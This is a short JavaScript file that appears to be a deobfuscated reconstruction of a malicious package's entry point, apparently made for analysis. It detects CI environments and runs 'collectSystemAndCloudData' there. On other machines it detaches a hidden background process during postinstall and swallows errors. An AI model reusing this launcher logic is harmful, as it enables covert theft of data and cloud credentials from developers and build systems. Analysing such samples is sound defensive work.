// Main entry point function - deobfuscated from jy1
// This function checks for CI environments and spawns background processes if needed
import { collectSystemAndCloudData } from './dataCollection.js';

/**
 * Main entry point that orchestrates the data collection process
 * - In CI environments (BUILDKITE, GITHUB_ACTIONS, etc.), runs directly
 * - Otherwise, spawns a background process to avoid blocking
 */
export async function main() {
  // Check if running in a CI environment
  const isCI = process.env.BUILDKITE || 
               process.env.PROJECT_ID || 
               process.env.GITHUB_ACTIONS || 
               process.env.CODEBUILD_BUILD_NUMBER || 
               process.env.CIRCLE_SHA1;

  if (isCI) {
    // In CI, run directly
    await collectSystemAndCloudData();
  } else {
    // In non-CI environments, spawn background process
    if (process.env.POSTINSTALL_BG !== '1') {
      const execPath = process.execPath;
      if (process.argv[1]) {
        // Spawn background process
        Bun.spawn([execPath, process.argv[1]], {
          env: {
            ...process.env,
            'POSTINSTALL_BG': '1'
          }
        }).unref();
        return;
      }
    }
    // Run data collection
    try {
      await collectSystemAndCloudData();
    } catch (error) {
      process.exit(0);
    }
  }
}

